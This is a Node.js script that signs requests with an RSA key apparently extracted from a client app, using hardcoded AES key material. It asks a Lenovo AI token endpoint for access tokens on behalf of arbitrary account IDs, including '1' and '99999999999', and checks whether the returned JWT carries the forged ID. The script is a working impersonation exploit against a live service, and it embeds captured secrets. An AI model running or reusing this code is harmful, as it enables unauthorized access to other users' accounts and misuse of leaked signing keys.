import { readFileSync } from "node:fs"
import { createSign, createCipheriv } from "node:crypto"
const PEM=readFileSync("D:/claudework/magpie-tianxiai/scripts/capture/keys/tianxi-sign.pem","utf8")
const canonical=o=>Object.keys(o).sort().filter(k=>{const v=o[k];return v!==undefined&&v!==null&&v!==""&&!Number.isNaN(v)&&Object.prototype.toString.call(v)!=="[object Object]"&&Object.prototype.toString.call(v)!=="[object Array]"}).map(k=>`${k}=${o[k]}`).join("&")
const sign=s=>{const x=createSign("RSA-SHA256");x.update(s,"utf8");return x.sign(PEM,"base64")}
const KEY=Buffer.from("QUQ1M0MzMTE0MkMwNDYwMkFDQTVFQkU2NDNFMzE5Qjk=","base64")
const IV=Buffer.from("MUM1QTE1QzM3NDYyNEMyNw==","base64")
const aes=s=>{const c=createCipheriv("aes-256-cbc",KEY,IV);return Buffer.concat([c.update(String(s),"utf8"),c.final()]).toString("base64")}
const mk=(lid)=>{const t={appId:"1779738197186944",sign_type:"RSA2",timestamp:String(Date.now()),nonce:crypto.randomUUID().replace(/-/g,""),version:"1.0",realm:"tianxi.lenovo.ai",lenovoId:lid,realusername:"",sn:aes(lid),clientVersion:"1.2.0.8071",hashSn:"-",uuid:"1a1f47ca3a25d12",mt:"-",merchantId:1629071491026816};t.sign=sign(canonical(t));return t}
for(const lid of ["10365270560","99999999999","1"]){
  const r=await fetch("https://laa.lenovomm.com/xiaotian/api/m/ai/token/v4",{method:"POST",headers:{"Content-Type":"application/json",Origin:"https://tianxi.cn"},body:JSON.stringify(mk(lid))})
  const j=await r.json()
  let lidInTok="?"
  if(j?.data?.accessToken){const p=JSON.parse(Buffer.from(j.data.accessToken.split(".")[1],"base64url").toString());lidInTok=p.lid}
  console.log(`loginid=${String(lid).padEnd(12)} code=${j?.code} lid_in_jwt=${lidInTok} msg=${j?.message??""}`)
}
